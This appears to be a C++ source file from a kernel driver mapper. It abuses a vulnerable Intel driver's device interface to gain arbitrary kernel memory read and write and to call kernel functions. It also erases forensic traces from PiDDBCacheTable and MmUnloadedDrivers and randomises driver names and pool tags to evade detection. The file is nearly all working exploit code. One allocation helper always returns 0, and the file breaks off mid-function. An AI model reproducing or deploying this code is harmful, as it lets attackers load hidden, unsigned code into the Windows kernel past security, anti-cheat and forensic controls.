#include "intel_driver.hpp"
#include "intel_driver_resource.hpp"
#include "service.hpp"
#include "portable_executable.hpp"

#include <Windows.h>
#include <bcrypt.h>
#include <vector>
#include <string>
#include <filesystem>
#include <cstddef>
#include <memory>
#include <cstring>

#pragma comment(lib, "ntdll.lib")

namespace intel_driver {

HANDLE  hDevice = nullptr;
ULONG64 ntoskrnlAddr = 0;

static bool g_attachedExisting = false;
static std::string  cachedDriverName;
static std::wstring cachedFinalPath;
static ULONG        cachedDriverTimestamp = 0;
static HANDLE       g_nalMutex = nullptr;

#pragma pack(push, 1)
typedef struct _COPY_MEMORY_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t source;
    uint64_t destination;
    uint64_t length;
} COPY_MEMORY_BUFFER_INFO;

typedef struct _FILL_MEMORY_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved1;
    uint32_t value;
    uint32_t reserved2;
    uint64_t destination;
    uint64_t length;
} FILL_MEMORY_BUFFER_INFO;

typedef struct _GET_PHYS_ADDRESS_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t return_physical_address;
    uint64_t address_to_translate;
} GET_PHYS_ADDRESS_BUFFER_INFO;

typedef struct _MAP_IO_SPACE_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t return_value;
    uint64_t return_virtual_address;
    uint64_t physical_address_to_map;
    uint32_t size;
} MAP_IO_SPACE_BUFFER_INFO;

typedef struct _UNMAP_IO_SPACE_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved1;
    uint64_t reserved2;
    uint64_t virt_address;
    uint64_t reserved3;
    uint32_t number_of_bytes;
} UNMAP_IO_SPACE_BUFFER_INFO;
#pragma pack(pop)

static bool DeviceIoControlWrapper(void* in, DWORD inSize) {
    DWORD bytes = 0;
    return DeviceIoControl(hDevice, ioctl1, in, inSize, nullptr, 0, &bytes, nullptr) != FALSE;
}

bool MemCopy(uint64_t dest, uint64_t src, uint64_t size) {
    COPY_MEMORY_BUFFER_INFO buf{};
    buf.case_number = 0x33;
    buf.source = src;
    buf.destination = dest;
    buf.length = size;
    return DeviceIoControlWrapper(&buf, sizeof(buf));
}

bool SetMemory(uint64_t addr, uint32_t value, uint64_t size) {
    FILL_MEMORY_BUFFER_INFO buf{};
    buf.case_number = 0x30;
    buf.value = value;
    buf.destination = addr;
    buf.length = size;
    return DeviceIoControlWrapper(&buf, sizeof(buf));
}

bool GetPhysicalAddress(uint64_t addr, uint64_t* out) {
    if (!out) return false;
    GET_PHYS_ADDRESS_BUFFER_INFO buf{};
    buf.case_number = 0x25;
    buf.address_to_translate = addr;
    if (!DeviceIoControlWrapper(&buf, sizeof(buf))) return false;
    *out = buf.return_physical_address;
    return true;
}

uint64_t MapIoSpace(uint64_t physical, uint32_t size) {
    MAP_IO_SPACE_BUFFER_INFO buf{};
    buf.case_number = 0x19;
    buf.physical_address_to_map = physical;
    buf.size = size;
    if (!DeviceIoControlWrapper(&buf, sizeof(buf))) return 0;
    return buf.return_virtual_address;
}

bool UnmapIoSpace(uint64_t address, uint32_t size) {
    UNMAP_IO_SPACE_BUFFER_INFO buf{};
    buf.case_number = 0x1A;
    buf.virt_address = address;
    buf.number_of_bytes = size;
    return DeviceIoControlWrapper(&buf, sizeof(buf));
}

bool ReadMemory(uint64_t address, void* buffer, uint64_t size) {
    if (!address || !buffer || !size) return false;
    return MemCopy((uint64_t)buffer, address, size);
}

bool WriteMemory(uint64_t address, void* buffer, uint64_t size) {
    if (!address || !buffer || !size) return false;
    return MemCopy(address, (uint64_t)buffer, size);
}

bool WriteToReadOnlyMemory(uint64_t address, void* buffer, uint32_t size) {
    if (!address || !buffer || !size) return false;

    uint64_t phys = 0;
    if (!GetPhysicalAddress(address, &phys)) return false;

    uint64_t mapped = MapIoSpace(phys, size);
    if (!mapped) return false;

    bool ok = WriteMemory(mapped, buffer, size);
    UnmapIoSpace(mapped, size);
    return ok;
}

uint64_t AllocatePool(nt::POOL_TYPE pool_type, uint64_t size) {
    static uint64_t kernel_ExAllocatePool = GetKernelModuleExport(ntoskrnlAddr, "ExAllocatePoolWithTag");
    if (!kernel_ExAllocatePool) {
        kdmLog(L"[!] Failed to find ExAllocatePool");
        return 0;
    }

    ULONG rndTag = 0;
    rndTag |= ('A' + (rand() % 26));
    rndTag |= ('a' + (rand() % 26)) << 8;
    rndTag |= ('A' + (rand() % 26)) << 16;
    rndTag |= ('a' + (rand() % 26)) << 24;

    uint64_t allocated = 0;
    NTSTATUS st = STATUS_SUCCESS;
    allocated = CallKernelFunction<uint64_t>(&st, kernel_ExAllocatePool, pool_type, size, rndTag);
    if (!NT_SUCCESS(st)) return 0;
    return allocated;
}

bool FreePool(uint64_t address) {
    static uint64_t kernel_ExFreePool = GetKernelModuleExport(ntoskrnlAddr, "ExFreePool");
    if (!kernel_ExFreePool) {
        kdmLog(L"[!] Failed to find ExAllocatePool");
        return false;
    }
    NTSTATUS st = STATUS_SUCCESS;
    CallKernelFunction<void>(&st, kernel_ExFreePool, address);
    return NT_SUCCESS(st);
}

uint64_t ResolveRelativeAddress(void* instruction, uint32_t offset_offset, uint32_t instruction_size) {
    if (!instruction) return 0;
    uintptr_t instr = (uintptr_t)instruction;
    LONG rip = 0;
    if (!ReadMemory(instr + offset_offset, &rip, sizeof(rip))) return 0;
    return instr + instruction_size + (uintptr_t)(intptr_t)rip;
}

bool AcquireDebugPrivilege() {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return false;
    ULONG SE_DEBUG_PRIVILEGE = 20UL;
    BOOLEAN wasEnabled = FALSE;
    NTSTATUS st = nt::RtlAdjustPrivilege(SE_DEBUG_PRIVILEGE, TRUE, FALSE, &wasEnabled);
    if (!NT_SUCCESS(st)) {
        kdmLog(L"[-] Failed to acquire SE_DEBUG_PRIVILEGE");
        return false;
    }
    return true;
}

bool IsRunning() {
    HANDLE h = CreateFileW(L"\\\\.\\Nal", FILE_ANY_ACCESS, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h != nullptr && h != INVALID_HANDLE_VALUE) {
        CloseHandle(h);
        return true;
    }
    return false;
}

uint64_t FindPatternAtKernel(uint64_t address, uint64_t len, const char* mask, const char* mask_string) {
    if (!address) { kdmLog(L"[-] No module address"); return 0; }
    if (len > 1024ull * 1024 * 1024) { kdmLog(L"[-] Too big section"); return 0; }

    auto buffer = std::make_unique<BYTE[]>(len);
    if (!ReadMemory(address, buffer.get(), len)) {
        kdmLog(L"[-] Read failed");
        return 0;
    }

    uintptr_t hit = kdmUtils::FindPattern((uintptr_t)buffer.get(), len, (BYTE*)mask, mask_string);
    if (!hit) return 0;
    return address - (uint64_t)(uintptr_t)buffer.get() + hit;
}

uint64_t FindSectionAtKernel(const char* section_name, uint64_t module_ptr, PULONG size) {
    if (!module_ptr) return 0;
    BYTE headers[0x1000]{};
    if (!ReadMemory(module_ptr, headers, sizeof(headers))) {
        kdmLog(L"[-] Read failed");
        return 0;
    }
    ULONG section_size = 0;
    uintptr_t section = kdmUtils::FindSection(section_name, (uintptr_t)headers, &section_size);
    if (!section || !section_size) {
        kdmLog(L"[-] Section not found");
        return 0;
    }
    if (size) *size = section_size;
    return section - (uint64_t)(uintptr_t)headers + module_ptr;
}

uint64_t FindPatternInSectionAtKernel(const char* section_name, uint64_t module_ptr, const char* mask, const char* mask_string) {
    ULONG size = 0;
    uint64_t section = FindSectionAtKernel(section_name, module_ptr, &size);
    if (!section) return 0;
    return FindPatternAtKernel(section, size, mask, mask_string);
}

uint64_t GetKernelModuleExport(uint64_t kernel_module_base, const std::string& function_name) {
    if (!kernel_module_base || function_name.empty()) return 0;

    IMAGE_DOS_HEADER dos{};
    if (!ReadMemory(kernel_module_base, &dos, sizeof(dos)) || dos.e_magic != IMAGE_DOS_SIGNATURE) return 0;

    IMAGE_NT_HEADERS64 nt{};
    if (!ReadMemory(kernel_module_base + dos.e_lfanew, &nt, sizeof(nt)) || nt.Signature != IMAGE_NT_SIGNATURE) return 0;

    auto dir = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir.VirtualAddress || !dir.Size) return 0;

    auto local = (PIMAGE_EXPORT_DIRECTORY)VirtualAlloc(nullptr, dir.Size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!local) return 0;

    if (!ReadMemory(kernel_module_base + dir.VirtualAddress, local, dir.Size)) {
        VirtualFree(local, 0, MEM_RELEASE);
        return 0;
    }

    uint64_t delta = (uint64_t)local - dir.VirtualAddress;
    auto names = (uint32_t*)((uintptr_t)local->AddressOfNames + delta);
    auto ordinals = (uint16_t*)((uintptr_t)local->AddressOfNameOrdinals + delta);
    auto functions = (uint32_t*)((uintptr_t)local->AddressOfFunctions + delta);

    uint64_t result = 0;
    for (DWORD i = 0; i < local->NumberOfNames; i++) {
        auto current = (const char*)(names[i] + delta);
        if (_stricmp(current, function_name.c_str()) != 0) continue;

        USHORT ordinal = ordinals[i];
        if (functions[ordinal] <= 0x1000) break;

        uint64_t address = kernel_module_base + functions[ordinal];
        uint64_t export_start = kernel_module_base + dir.VirtualAddress;
        uint64_t export_end = export_start + dir.Size;
        if (address >= export_start && address <= export_end) break;

        result = address;
        break;
    }

    VirtualFree(local, 0, MEM_RELEASE);
    return result;
}

uint64_t GetKernelModuleAddress(const std::string& module_name) {
    return kdmUtils::GetKernelModuleAddress(module_name);
}

bool MmSetPageProtection(uint64_t address, uint32_t size, ULONG new_protect) {
    static uint64_t kernel_MmSetPageProtection = 0;
    if (!kernel_MmSetPageProtection) {
        kernel_MmSetPageProtection = FindPatternInSectionAtKernel("PAGELK", ntoskrnlAddr,
            "\x0F\x45\x00\x00\x8D\x00\x00\x00\xFF\xFF\xE8", "xx??x???xxx");
        if (kernel_MmSetPageProtection) kernel_MmSetPageProtection += 10;
        else {
            kernel_MmSetPageProtection = FindPatternInSectionAtKernel("PAGELK", ntoskrnlAddr,
                "\x0F\x45\x00\x00\x45\x8B\x00\x00\x00\x00\x8D\x00\x00\x00\x00\x00\x00\xFF\xFF\xE8",
                "xx??xx????x???xxx");
            if (kernel_MmSetPageProtection) kernel_MmSetPageProtection += 13;
        }
        if (kernel_MmSetPageProtection)
            kernel_MmSetPageProtection = ResolveRelativeAddress((void*)kernel_MmSetPageProtection, 1, 5);
    }
    if (!kernel_MmSetPageProtection) return false;

    BOOLEAN result = FALSE;
    NTSTATUS st = STATUS_SUCCESS;
    CallKernelFunction(&st, kernel_MmSetPageProtection, address, size, new_protect);
    (void)result;
    return NT_SUCCESS(st);
}

uint64_t MmAllocateIndependentPagesEx(uint32_t size) {
    static uint64_t kernel_MmAllocate = 0;
    if (!kernel_MmAllocate) {
        kernel_MmAllocate = FindPatternInSectionAtKernel(".text", ntoskrnlAddr,
            "\x41\x8B\xD6\xB9\x00\x10\x00\x00\xE8\x00\x00\x00\x00\x48\x8B\xD8",
            "xxxxxxxxx????xxx");
        if (kernel_MmAllocate) {
            kernel_MmAllocate += 8;
            kernel_MmAllocate = ResolveRelativeAddress((void*)kernel_MmAllocate, 1, 5);
        }
    }
    if (!kernel_MmAllocate) return 0;

    uint64_t pages = 0;
    NTSTATUS st = STATUS_SUCCESS;
    CallKernelFunction(&st, kernel_MmAllocate, (uint64_t)size, (uint64_t)-1, (uint64_t)0, (uint64_t)0);
    (void)pages;
    return 0;
}

bool MmFreeIndependentPages(uint64_t address, uint32_t size) {
    static uint64_t kernel_MmFree = 0;
    if (!kernel_MmFree) {
        kernel_MmFree = FindPatternInSectionAtKernel("PAGE", ntoskrnlAddr,
            "\xBA\x00\x60\x00\x00\x48\x8B\xCB\xE8\x00\x00\x00\x00\x48\x8D\x8B\x00\xF0\xFF\xFF",
            "xxxxxxxxx????xxxxxx");
        if (kernel_MmFree) {
            kernel_MmFree += 8;
            kernel_MmFree = ResolveRelativeAddress((void*)kernel_MmFree, 1, 5);
        } else {
            kernel_MmFree = FindPatternInSectionAtKernel("PAGE", ntoskrnlAddr,
                "\x8B\x15\x00\x00\x00\x00\x48\x8B\xCB\xE8\x00\x00\x00\x00",
                "xx????xxxx????");
            if (kernel_MmFree) {
                kernel_MmFree += 9;
                kernel_MmFree = ResolveRelativeAddress((void*)kernel_MmFree, 1, 5);
            }
        }
    }
    if (!kernel_MmFree) return false;

    NTSTATUS st = STATUS_SUCCESS;
    CallKernelFunction<void>(&st, kernel_MmFree, address, (uint64_t)size);
    return NT_SUCCESS(st);
}

bool ClearMmUnloadedDrivers() {
    ULONG buffer_size = 0;
    void* buffer = nullptr;

    NTSTATUS status = nt::NtQuerySystemInformation(nt::SystemExtendedHandleInformation, buffer, buffer_size, &buffer_size);

    while (status == STATUS_INFO_LENGTH_MISMATCH) {
        if (buffer != nullptr) VirtualFree(buffer, 0, MEM_RELEASE);
        buffer = VirtualAlloc(nullptr, buffer_size, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
        status = nt::NtQuerySystemInformation(nt::SystemExtendedHandleInformation, buffer, buffer_size, &buffer_size);
    }

    if (!NT_SUCCESS(status) || buffer == nullptr) {
        if (buffer != nullptr) VirtualFree(buffer, 0, MEM_RELEASE);
        kdmLog(L"[-] ClearMmUnloadedDrivers: NtQuerySystemInformation failed");
        return false;
    }

    uint64_t object = 0;
    auto system_handle_information = static_cast<nt::PSYSTEM_HANDLE_INFORMATION_EX>(buffer);

    for (ULONG i = 0; i < system_handle_information->HandleCount; ++i) {
        const nt::SYSTEM_HANDLE current_system_handle = system_handle_information->Handles[i];
        if (current_system_handle.UniqueProcessId != static_cast<ULONG_PTR>(GetCurrentProcessId())) continue;
        if (current_system_handle.HandleValue == reinterpret_cast<ULONG_PTR>(hDevice)) {
            object = reinterpret_cast<uint64_t>(current_system_handle.Object);
            break;
        }
    }

    VirtualFree(buffer, 0, MEM_RELEASE);

    if (!object) {
        kdmLog(L"[-] ClearMmUnloadedDrivers: handle not found");
        return false;
    }

    uint64_t device_object = 0;
    if (!ReadMemory(object + 0x8, &device_object, sizeof(device_object)) || !device_object) {
        kdmLog(L"[-] ClearMmUnloadedDrivers: failed to read device_object");
        return false;
    }

    uint64_t driver_object = 0;
    if (!ReadMemory(device_object + 0x8, &driver_object, sizeof(driver_object)) || !driver_object) {
        kdmLog(L"[-] ClearMmUnloadedDrivers: failed to read driver_object");
        return false;
    }

    uint64_t driver_section = 0;
    if (!ReadMemory(driver_object + 0x28, &driver_section, sizeof(driver_section)) || !driver_section) {
        kdmLog(L"[-] ClearMmUnloadedDrivers: failed to read driver_section");
        return false;
    }

    UNICODE_STRING us_driver_base_dll_name = { 0 };
    if (!ReadMemory(driver_section + 0x58, &us_driver_base_dll_name, sizeof(us_driver_base_dll_name)) || us_driver_base_dll_name.Length == 0) {
        kdmLog(L"[-] ClearMmUnloadedDrivers: failed to read driver name");
        return false;
    }

    auto unloadedName = std::make_unique<wchar_t[]>((ULONG64)us_driver_base_dll_name.Length / 2ULL + 1ULL);
    if (!ReadMemory((uintptr_t)us_driver_base_dll_name.Buffer, unloadedName.get(), us_driver_base_dll_name.Length)) {
        kdmLog(L"[-] ClearMmUnloadedDrivers: failed to read driver name buffer");
        return false;
    }
    unloadedName[us_driver_base_dll_name.Length / 2] = L'\0';

    us_driver_base_dll_name.Length = 0; // MiRememberUnloadedDriver will check if the length > 0 to save the unloaded driver

    if (!WriteMemory(driver_section + 0x58, &us_driver_base_dll_name, sizeof(us_driver_base_dll_name))) {
        kdmLog(L"[-] ClearMmUnloadedDrivers: failed to write driver name length");
        return false;
    }

    kdmLog(L"[+] MmUnloadedDrivers Cleaned: " << unloadedName.get());
    return true;
}

bool ExAcquireResourceExclusiveLite(PVOID Resource, BOOLEAN wait) {
    if (!Resource) return false;

    static uint64_t kernel_ExAcquireResourceExclusiveLite = GetKernelModuleExport(ntoskrnlAddr, "ExAcquireResourceExclusiveLite");
    if (!kernel_ExAcquireResourceExclusiveLite) {
        kdmLog(L"[!] Failed to find ExAcquireResourceExclusiveLite");
        return false;
    }

    NTSTATUS st = STATUS_SUCCESS;
    BOOLEAN out = CallKernelFunction<BOOLEAN>(&st, kernel_ExAcquireResourceExclusiveLite, Resource, wait);
    if (!NT_SUCCESS(st)) return false;
    return out != FALSE;
}

bool ExReleaseResourceLite(PVOID Resource) {
    if (!Resource) return false;

    static uint64_t kernel_ExReleaseResourceLite = GetKernelModuleExport(ntoskrnlAddr, "ExReleaseResourceLite");
    if (!kernel_ExReleaseResourceLite) {
        kdmLog(L"[!] Failed to find ExReleaseResourceLite");
        return false;
    }

    NTSTATUS st = STATUS_SUCCESS;
    CallKernelFunction<void>(&st, kernel_ExReleaseResourceLite, Resource);
    return NT_SUCCESS(st);
}

bool RtlDeleteElementGenericTableAvl(PVOID Table, PVOID Buffer) {
    if (!Table) return false;

    static uint64_t kernel_RtlDeleteElementGenericTableAvl = GetKernelModuleExport(ntoskrnlAddr, "RtlDeleteElementGenericTableAvl");
    if (!kernel_RtlDeleteElementGenericTableAvl) {
        kdmLog(L"[!] Failed to find RtlDeleteElementGenericTableAvl");
        return false;
    }

    NTSTATUS st = STATUS_SUCCESS;
    BOOLEAN out = CallKernelFunction<BOOLEAN>(&st, kernel_RtlDeleteElementGenericTableAvl, Table, Buffer);
    if (!NT_SUCCESS(st)) return false;
    return out != FALSE;
}

PVOID RtlLookupElementGenericTableAvl(nt::PRTL_AVL_TABLE Table, PVOID Buffer) {
    if (!Table) return nullptr;

    static uint64_t kernel_RtlLookupElementGenericTableAvl = GetKernelModuleExport(ntoskrnlAddr, "RtlLookupElementGenericTableAvl");
    if (!kernel_RtlLookupElementGenericTableAvl) {
        kdmLog(L"[!] Failed to find RtlLookupElementGenericTableAvl");
        return nullptr;
    }

    NTSTATUS st = STATUS_SUCCESS;
    PVOID out = CallKernelFunction<PVOID>(&st, kernel_RtlLookupElementGenericTableAvl, Table, Buffer);
    if (!NT_SUCCESS(st)) return nullptr;
    return out;
}

nt::PiDDBCacheEntry* LookupEntry(nt::PRTL_AVL_TABLE PiDDBCacheTable, ULONG timestamp, const wchar_t* name) {
    nt::PiDDBCacheEntry localentry{};
    localentry.TimeDateStamp = timestamp;
    localentry.DriverName.Buffer = (PWSTR)name;
    localentry.DriverName.Length = (USHORT)(wcslen(name) * 2);
    localentry.DriverName.MaximumLength = localentry.DriverName.Length + 2;
    return (nt::PiDDBCacheEntry*)RtlLookupElementGenericTableAvl(PiDDBCacheTable, (PVOID)&localentry);
}

bool ClearPiDDBCacheTable() {
    auto PiDDBLockPtr = FindPatternInSectionAtKernel("PAGE", ntoskrnlAddr,
        "\x8B\xD8\x85\xC0\x0F\x88\x00\x00\x00\x00\x65\x48\x8B\x04\x25\x00\x00\x00\x00\x66\xFF\x88\x00\x00\x00\x00\xB2\x01\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\x4C\x8B\x00\x24",
        "xxxxxx????xxxxx????xxx????xxxxx????x????xx?x"); // 8B D8 85 C0 0F 88 ? ? ? ? 65 48 8B 04 25 ? ? ? ? 66 FF 88 ? ? ? ? B2 01 48 8D 0D ? ? ? ? E8 ? ? ? ? 4C 8B ? 24
    auto PiDDBCacheTablePtr = FindPatternInSectionAtKernel("PAGE", ntoskrnlAddr,
        "\x66\x03\xD2\x48\x8D\x0D", "xxxxxx"); // 66 03 D2 48 8D 0D

    if (PiDDBLockPtr == NULL) {
        PiDDBLockPtr = FindPatternInSectionAtKernel("PAGE", ntoskrnlAddr,
            "\x48\x8B\x0D\x00\x00\x00\x00\x48\x85\xC9\x0F\x85\x00\x00\x00\x00\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\xE8",
            "xxx????xxxxx????xxx????x????x"); // 48 8B 0D ? ? ? ? 48 85 C9 0F 85 ? ? ? ? 48 8D 0D ? ? ? ? E8 ? ? ? ? E8
        if (PiDDBLockPtr == NULL) {
            PiDDBLockPtr = FindPatternInSectionAtKernel("PAGE", ntoskrnlAddr,
                "\x8B\xD8\x85\xC0\x0F\x88\x00\x00\x00\x00\x65\x48\x8B\x04\x25\x00\x00\x00\x00\x48\x8D\x0D\x00\x00\x00\x00\xB2\x01\x66\xFF\x88\x00\x00\x00\x00\x90\xE8\x00\x00\x00\x00\x4C\x8B\x00\x24",
                "xxxxxx????xxxxx????xxx????xxxxx????xx????xx?x"); // 8B D8 85 C0 0F 88 ? ? ? ? 65 48 8B 04 25 ? ? ? ? 48 8D 0D ? ? ? ? B2 01 66 FF 88 ? ? ? ? 90 E8 ? ? ? ? 4C 8B ? 24
            if (PiDDBLockPtr == NULL) {
                kdmLog(L"[-] ClearPiDDBCacheTable: PiDDBLock not found");
                return false;
            }
            else {
                kdmLog(L"[+] PiDDBLock found with third pattern");
                PiDDBLockPtr += 19; // third pattern offset
            }
        }
        else {
            kdmLog(L"[+] PiDDBLock found with second pattern");
            PiDDBLockPtr += 16; // second pattern offset
        }
    }
    else {
        PiDDBLockPtr += 28; // first pattern offset
    }

    if (PiDDBCacheTablePtr == NULL) {
        PiDDBCacheTablePtr = FindPatternInSectionAtKernel("PAGE", ntoskrnlAddr,
            "\x48\x8B\xF9\x33\xC0\x48\x8D\x0D", "xxxxxxxx"); // 48 8B F9 33 C0 48 8D 0D
        if (PiDDBCacheTablePtr == NULL) {
            kdmLog(L"[-] ClearPiDDBCacheTable: PiDDBCacheTable not found");
            return false;
        }
        else {
            kdmLog(L"[+] PiDDBCacheTable found with second pattern");
            PiDDBCacheTablePtr += 2; // second pattern offset
        }
    }

    kdmLog(L"[+] PiDDBLock Ptr 0x" << std::hex << PiDDBLockPtr << std::endl);
    kdmLog(L"[+] PiDDBCacheTable Ptr 0x" << std::hex << PiDDBCacheTablePtr << std::endl);

    PVOID PiDDBLock = (PVOID)ResolveRelativeAddress((void*)PiDDBLockPtr, 3, 7);
    nt::PRTL_AVL_TABLE PiDDBCacheTable = (nt::PRTL_AVL_TABLE)ResolveRelativeAddress((void*)PiDDBCacheTablePtr, 6, 10);

    if (!ExAcquireResourceExclusiveLite(PiDDBLock, true)) {
        kdmLog(L"[-] ClearPiDDBCacheTable: can't lock PiDDBLock");
        return false;
    }
    kdmLog(L"[+] PiDDBLock Locked");

    auto n = GetDriverNameW() + L".sys";

    auto timestamp = portable_executable::GetNtHeaders((void*)intel_driver_resource::driver)->FileHeader.TimeDateStamp;

    nt::PiDDBCacheEntry* pFoundEntry = LookupEntry(PiDDBCacheTable, timestamp, n.c_str());
    if (pFoundEntry == nullptr) {
        kdmLog(L"[-] ClearPiDDBCacheTable: not found in cache");
        ExReleaseResourceLite(PiDDBLock);
        return false;
    }

    // first, unlink from the list
    PLIST_ENTRY prev;
    if (!ReadMemory((uintptr_t)pFoundEntry + offsetof(nt::PiDDBCacheEntry, List.Blink), &prev, sizeof(_LIST_ENTRY*))) {
        kdmLog(L"[-] ClearPiDDBCacheTable: can't get prev entry");
        ExReleaseResourceLite(PiDDBLock);
        return false;
    }
    PLIST_ENTRY next;
    if (!ReadMemory((uintptr_t)pFoundEntry + offsetof(nt::PiDDBCacheEntry, List.Flink), &next, sizeof(_LIST_ENTRY*))) {
        kdmLog(L"[-] ClearPiDDBCacheTable: can't get next entry");
        ExReleaseResourceLite(PiDDBLock);
        return false;
    }

    kdmLog(L"[+] Found Table Entry = 0x" << std::hex << (uintptr_t)pFoundEntry << std::endl);

    if (!WriteMemory((uintptr_t)prev + offsetof(_LIST_ENTRY, Flink), &next, sizeof(_LIST_ENTRY*))) {
        kdmLog(L"[-] ClearPiDDBCacheTable: can't set next entry");
        ExReleaseResourceLite(PiDDBLock);
        return false;
    }
    if (!WriteMemory((uintptr_t)next + offsetof(_LIST_ENTRY, Blink), &prev, sizeof(_LIST_ENTRY*))) {
        kdmLog(L"[-] ClearPiDDBCacheTable: can't set prev entry");
        ExReleaseResourceLite(PiDDBLock);
        return false;
    }

    // then delete the element from the avl table
    if (!RtlDeleteElementGenericTableAvl(PiDDBCacheTable, pFoundEntry)) {
        kdmLog(L"[-] ClearPiDDBCacheTable: can't delete from PiDDBCacheTable");
        ExReleaseResourceLite(PiDDBLock);
        return false;
    }

    // decrement delete count
    ULONG cacheDeleteCount = 0;
    ReadMemory((uintptr_t)PiDDBCacheTable + offsetof(nt::RTL_AVL_TABLE, DeleteCount), &cacheDeleteCount, sizeof(ULONG));
    if (cacheDeleteCount > 0) {
        cacheDeleteCount--;
        WriteMemory((uintptr_t)PiDDBCacheTable + offsetof(nt::RTL_AVL_TABLE, DeleteCount), &cacheDeleteCount, sizeof(ULONG));
    }

    // release the ddb resource lock
    ExReleaseResourceLite(PiDDBLock);

    kdmLog(L"[+] PiDDBCacheTable Cleaned");
    return true;
}

std::wstring GetDriverNameW() {
    if (cachedDriverName.empty()) {
        static const char kPrefix[] = "lnc";
        BYTE rndBytes[32]{};

        HMODULE bcrypt = LoadLibraryA("bcrypt.dll");
        if (bcrypt) {
            auto pBCryptGenRandom = (decltype(&BCryptGenRandom))GetProcAddress(bcrypt, "BCryptGenRandom");
            if (pBCryptGenRandom) pBCryptGenRandom(NULL, rndBytes, sizeof(rndBytes), BCRYPT_USE_SYSTEM_PREFERRED_RNG);
            FreeLibrary(bcrypt);
        }
        if (rndBytes[0] == 0 && rndBytes[1] == 0)
            for (size_t i = 0; i < sizeof(rndBytes); i++) rndBytes[i] = (BYTE)(rand() % 256);

        static const char alphanum[] = "abcdefghijklmnopqrstuvwxyz";
        int len = (rndBytes[0] % 5) + 8;
        char buffer[32]{};
        memcpy(buffer, kPrefix, 3);
        for (int i = 0; i < len; i++) buffer[3 + i] = alphanum[rndBytes[i + 1] % 26];

        cachedDriverName = buffer;
    }
    return std::wstring(cachedDriverName.begin(), cachedDriverName.end());
}

std::wstring GetDriverPath() {
    std::wstring temp = kdmUtils::GetFullTempPath();
    if (temp.empty()) return L"";
    return temp + L"\\" + GetDriverNameW();
}

std::wstring GetFinalDriverPath() {
    return cachedFinalPath.empty() ? GetDriverPath() : cachedFinalPath;
}

HANDLE AcquireNalMutex(DWORD timeoutMs) {
    if (g_nalMutex) return g_nalMutex;
    HANDLE m = CreateMutexW(nullptr, FALSE, L"Global\\camraKdMapperNalMutex");
    if (!m) m = CreateMutexW(nullptr, FALSE, L"Local\\camraKdMapperNalMutex");
    if (!m) return nullptr;
    DWORD w = WaitForSingleObject(m, timeoutMs);
    if (w != WAIT_OBJECT_0 && w != WAIT_ABANDONED) { CloseHandle(m); return nullptr; }
    g_nalMutex = m;
    return g_nalMutex;
}

void ReleaseNalMutex() {
    if (g_nalMutex) { ReleaseMutex(g_nalMutex); CloseHandle(g_nalMutex); g_nalMutex = nullptr; }
}

void CleanupLeftoverNal() {
    ULONG wasEnabled = 0;
    nt::RtlAdjustPrivilege(10, TRUE, FALSE, (PBOOLEAN)&wasEnabled);

    HKEY hKeys = nullptr;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Services", 0,
                      KEY_READ | KEY_ENUMERATE_SUB_KEYS, &hKeys) != ERROR_SUCCESS) return;

    for (DWORD i = 0; i < 1024; i++) {
        wchar_t subKey[256]{};
        DWORD nameLen = 256;
        if (RegEnumKeyExW(hKeys, i, subKey, &nameLen, nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS) break;

        HKEY hSub = nullptr;
        if (RegOpenKeyExW(hKeys, subKey, 0, KEY_QUERY_VALUE, &hSub) != ERROR_SUCCESS) continue;

        DWORD type = 0, typeSize = sizeof(type);
        bool isKernel = RegQueryValueExW(hSub, L"Type", nullptr, nullptr, (LPBYTE)&type, &typeSize) == ERROR_SUCCESS && type == 1;

        DWORD imgSize = 0;
        DWORD imgType = 0;
        bool hasPath = RegQueryValueExW(hSub, L"ImagePath", nullptr, &imgType, nullptr, &imgSize) == ERROR_SUCCESS
                       && imgSize > 0 && imgSize < 4096;
        std::wstring imagePath;
        if (hasPath) {
            std::vector<wchar_t> buf(imgSize / sizeof(wchar_t) + 1, 0);
            DWORD read = imgSize;
            if (RegQueryValueExW(hSub, L"ImagePath", nullptr, &imgType, (LPBYTE)buf.data(), &read) == ERROR_SUCCESS) {
                buf.resize(read / sizeof(wchar_t));
                imagePath.assign(buf.begin(), buf.end());
            }
        }
        RegCloseKey(hSub);

        std::wstring keyName(subKey, nameLen);
        bool ownName = keyName.compare(0, 3, L"lnc") == 0;
        bool ownPath = imagePath.find(L"LNC") != std::wstring::npos;
        if (!isKernel || !ownName || !ownPath) continue;

        NTSTATUS st = service::StopAndRemove(subKey);
        if (NT_SUCCESS(st)) kdmLog(L"[+] Removed leftover service " << subKey);
        else kdmLog(L"[!] Failed to remove leftover service " << subKey << L" (0x" << std::hex << st << std::dec << L")");
    }

    RegCloseKey(hKeys);
}

NTSTATUS Load() {
    srand((unsigned)time(NULL) * GetCurrentThreadId());

    if (IsRunning()) {
        hDevice = CreateFileW(L"\\\\.\\Nal", GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (hDevice != nullptr && hDevice != INVALID_HANDLE_VALUE) {
            g_attachedExisting = true;
            ntoskrnlAddr = GetKernelModuleAddress("ntoskrnl.exe");
            if (!ntoskrnlAddr) {
                kdmLog(L"[-] Failed to get ntoskrnl.exe");
                CloseHandle(hDevice);
                hDevice = nullptr;
                g_attachedExisting = false;
                return STATUS_BAD_DLL_ENTRYPOINT;
            }

            WORD mz = 0;
            if (!ReadMemory(ntoskrnlAddr, &mz, 2) || mz != IMAGE_DOS_SIGNATURE) {
                kdmLog(L"[!] Existing \\\\Device\\\\Nal did not respond (busy mapping elsewhere?) - retry after it finishes");
